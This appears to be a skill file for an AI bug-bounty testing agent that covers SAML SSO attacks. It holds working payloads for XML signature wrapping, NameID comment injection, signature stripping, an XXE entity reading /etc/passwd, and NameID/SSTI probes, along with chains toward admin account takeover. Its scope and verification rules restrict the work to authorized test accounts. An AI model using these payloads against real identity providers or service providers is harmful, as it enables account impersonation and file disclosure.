---
name: hunt-saml
description: >
  Use when testing SAML 2.0 Single Sign-On Assertion Consumer Service endpoints (/saml/acs, /sso/saml, /Shibboleth.sso, ADFS) for XML Signature Wrapping (XSW1-XSW8), NameID XML comment injection (CVE-2017-11428, CVE-2016-5697), signature stripping, key confusion, missing AudienceRestriction validation, assertion replay, or SAML XXE. Do not use for OAuth2/OIDC flows (use hunt-oauth) or non-SAML XML APIs (use hunt-xxe).
---

# SAML 2.0 / SSO Security Testing

## Objective

Identify and verify cryptographic, XML-canonicalization, and assertion-validation flaws in SAML 2.0 Service Providers that enable cross-user or cross-tenant impersonation.

## When To Use

- SSO flows posting Base64 or Redirect-DEFLATE `SAMLResponse` payloads to `/saml/acs`, `/sso/saml`, `/auth/saml/callback`, or `/Shibboleth.sso`.
- **Do NOT use when** testing OAuth 2.0/OIDC JSON/JWT flows (use `hunt-oauth`) or standalone XML REST/SOAP endpoints (use `hunt-xxe`).

## Workflow Steps

## 20. SAML / SSO ATTACKS
> SSO bugs frequently pay High–Critical. XML parsers are notoriously inconsistent.

### Attack Surface
```bash
### Find SAML endpoints
cat recon/$TARGET/urls.txt | grep -iE "saml|sso|login.*redirect|oauth|idp|sp"
### Key endpoints: /saml/acs (assertion consumer service), /sso/saml, /auth/saml/callback
```

### Attack 1: XML Signature Wrapping (XSW)
```xml
<!-- BEFORE: valid assertion by user@company.com -->
<saml:Response>
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- Valid, covers ID=legit --></ds:Signature>
  </saml:Assertion>
</saml:Response>

<!-- AFTER: inject evil assertion. Signature still validates (covers #legit).
     App processes the FIRST assertion found = evil. -->
<saml:Response>
  <saml:Assertion ID="evil">
    <NameID>admin@company.com</NameID>  <!-- Attacker-controlled -->
  </saml:Assertion>
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- Valid --></ds:Signature>
  </saml:Assertion>
</saml:Response>
```

### Attack 2: Comment Injection in NameID
```xml
<!-- Attacker registers/controls account: admin@company.com.evil.com -->
<NameID>admin@company.com<!---->.evil.com</NameID>
<!-- Signed canonical form (C14N without-comments strips the comment BEFORE
     digest): "admin@company.com.evil.com" — the value the signature covers. -->
<!-- App's XML processor also strips the comment but only reads the text node
     UP TO the comment boundary: "admin@company.com" — a DIFFERENT effective
     identity than was signed. The discrepancy is the bug. -->
<!-- Works when signer's C14N and app's text extraction disagree on comments.
     CVE-2017-11428 (Ruby-SAML / OneLogin), CVE-2016-5697. -->
```

### Attack 3: Signature Stripping
```
1. Decode SAMLResponse: echo "BASE64" | base64 -d | xmllint --format - > saml.xml
2. Delete the entire <Signature> element
3. Change NameID to admin@company.com
4. Re-encode: base64 -w0 saml.xml  (POST binding = raw base64, NO compression; Redirect binding uses raw DEFLATE — not gzip)
5. Submit — if server doesn't verify signature presence = admin ATO
```

### Attack 4: XXE in SAML Assertion
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<saml:Assertion>
  <NameID>&xxe;</NameID>
</saml:Assertion>
```

### Attack 5: NameID Manipulation
```
Test these NameID values:
- admin@company.com (generic admin)
- administrator@company.com
- support@target.com
- Any email found in disclosed reports for this program
- ${7*7} (SSTI if NameID gets rendered in a template)
```

### Tools
```bash
### SAMLRaider (Burp extension) — automated XSW testing
### BApp Store → SAMLRaider → intercept SAMLResponse → SAML Raider tab

### Manual workflow:
echo "BASE64_SAML" | base64 -d > saml.xml
### Edit saml.xml
base64 -w0 saml.xml  # Re-encode
### URL-encode the result before sending as SAMLResponse parameter
```

### SAML Triage
```
XSW successful   = Critical (ATO any user)
Sig stripping    = Critical (ATO any user)
Comment injection = High (ATO admin)
XXE in assertion = High (file read / SSRF)
NameID manip     = Medium/High (depends on what NameID maps to)
```

---

## Related Skills & Chains

- **`hunt-ato`** — SAML XSW with absent audience-restriction validation is the canonical SP-impersonation-of-admin chain. Chain primitive: XSW1 attack relocates signed assertion to a secondary position + injects evil assertion with `NameID=admin@target.com` in primary position + SP processes first assertion (the evil one) + SP doesn't validate `<AudienceRestriction>` so an assertion intended for IdP-A is accepted by SP-B → admin ATO across federated tenant boundary.
- **`hunt-auth-bypass`** — SAML signature-stripping is the textbook auth-bypass pattern; this skill provides the SAML mechanics, hunt-auth-bypass provides the broader bypass-discipline. Chain primitive: capture valid SAMLResponse → regex-strip `<ds:Signature>` element entirely → modify `<NameID>` to admin → re-encode base64 → POST to `/saml/acs` → SP wantAssertionsSigned=false silently accepts → admin session issued without any cryptographic challenge.
- **`hunt-oauth`** — SAML-fronted OAuth issuers turn assertion-level bugs into token-level ATO. Chain primitive: SP issues OAuth bearer tokens after SAML assertion validation + XSW alters NameID to admin → SP's token endpoint issues OAuth token bearing admin claims → all downstream OAuth-scoped APIs (admin API, billing API, user-management API) grant admin access from a single forged assertion.
- **`hunt-xxe`** — SAML assertions ARE XML; XXE in the assertion parser is a separate chain on top of XSW. Chain primitive: SAML parser without `disallow-doctype-decl` + `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` in assertion + `<NameID>&xxe;</NameID>` → SP renders/logs NameID → /etc/passwd contents leak in error response or audit log → file-read primitive on SAML SP infrastructure.
- **`security-arsenal`** — Pull the SAML/XSW Payload Catalog (XSW1-XSW8 templates, comment-injection variants for libxml/Xerces/MSXML parser differences, signature-wrapping with multiple Reference elements, key-confusion payloads where attacker-IdP-signed assertions are accepted by trust-naive SPs) and the always-rejected list for "SAMLResponse accepted on the wrong endpoint" claims that don't actually validate.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on a SAML "vulnerability" that only modifies non-security-relevant attributes (display name, locale) without altering NameID, AuthnContext, or role-bearing AttributeStatements. Theoretical XML manipulation that doesn't cross an authorization boundary is Informational, not Critical — the auth-decision-changing step is the gate.

<!-- VULNIX-ADDED: AttributeStatement role injection inside XSW & InResponseTo/NotOnOrAfter replay window checks -->
### `AttributeStatement` Role Injection & `InResponseTo` / `NotOnOrAfter` Checks
- **Role/Group `AttributeStatement` tampering inside XSW**: Even when `<NameID>` is validated against a user email, many enterprise SPs authorize admin access via `<saml:Attribute Name="role"><saml:AttributeValue>admin</saml:AttributeValue></saml:Attribute>`—test injecting elevated role attributes inside XSW assertions.
- **`InResponseTo` & `NotOnOrAfter` replay window**: Check whether SP-initiated `SAMLResponse` validation enforces `InResponseTo` binding and rejects assertions replayed past `NotOnOrAfter`.

<!-- VULNIX-ADDED: Class-specific System One verification criteria -->
## Verification (System One)

<!-- VULNIX-ADDED: Comprehensive System One verification gate for SAML (remediating Stage 2 hard failure) -->
- **Authorization-Boundary Proof Required**: Altering cosmetic attributes (display name, locale) or observing `200 OK` without an authenticated session is NOT a vulnerability.
- **Concrete Impersonation / File-Read Proof**:
  1. **XSW / Signature Stripping / Key Confusion / Comment Injection / Audience**: Prove the SP accepts the manipulated `SAMLResponse` and issues a **working authenticated session** (`Set-Cookie` / Bearer token) for a **different target test user or elevated role** (confirmed via `/api/me` or `/admin` as `qa-admin@company.example`).
  2. **Assertion Replay**: Prove a previously consumed `SAMLResponse` (same `Assertion ID`) issues a fresh valid session on a second submission after logout.
  3. **SAML XXE**: Prove parser execution via OOB DNS/HTTP callback or benign local file contents.
- **Mandatory Negative Control**: Include a failed control submission (tampered `<NameID>` *with* intact signature and no XSW) returning `401`/`403` signature rejection to prove the SP actually checks signatures on normal requests.
- No finding from this skill is reported as confirmed until it also passes the triage-validation 7-Question Gate.

<!-- VULNIX-ADDED: Authorized scope and class-specific safety boundaries -->
## Boundaries

- Follow `scope.md` strictly. Test impersonation exclusively against dedicated test/staging accounts (`qa-admin@company.example`)—never impersonate real employee or third-party accounts.

<!-- VULNIX-ADDED: Worked Vulnix confirmed finding example -->
<!-- VULNIX-ADDED: sub-agent mapping -->
## Sub-Agent Mapping
- **recon-agent:** Captures SAML `AuthnRequest`/`SAMLResponse` XML, SP metadata (`/saml/metadata`, `FederationMetadata.xml`), and `RelayState` parameters.
- **test-agent:** Tests `XSW1–XSW8` XML signature wrapping via SAMLRaider, signature stripping, `NameID` comment injection (`<!---->`), XXE, and `RelayState` open redirects.
- **verification-agent:** Runs this skill's `## Verification (System One)` section, then the `triage-validation` 7-Question Gate, before any finding is confirmed.
- **report-agent:** Not applicable — findings flow to `report-writing` (or `redteam-report-template` / `bugcrowd-reporting`) after `verification-agent` confirms them.

## Example Output

- **Type**: SAML XML Signature Wrapping (XSW1) Leading to Account Takeover (CWE-347)
- **Endpoint/Target**: `POST /sso/saml/acs`
- **Evidence**: Direct `<NameID>` tampering returned `403 Invalid Signature` (negative control). Applying XSW1 (prepending unsigned `<Assertion ID="_evil">` with `NameID=qa-admin@company.example` before the validly signed `<Assertion ID="_legit">`) caused `/sso/saml/acs` to issue a valid `qa-admin` session verified on `GET /api/v1/me` (`"role":"admin"`).
- **Severity**: Critical (CVSS 9.8) — Arbitrary SSO tenant/admin impersonation.
- **Reproduction Steps**:
  1. Capture valid `SAMLResponse` for `qa-user@company.example` and verify direct `NameID` edit fails with `403`.
  2. Apply XSW1 with `NameID=qa-admin@company.example`, Base64/URL-encode, and POST to `/sso/saml/acs`.
  3. Call `GET /api/v1/me` with the issued session cookie.

<!-- VULNIX-ADDED: Vulnix sub-agent phase mapping -->
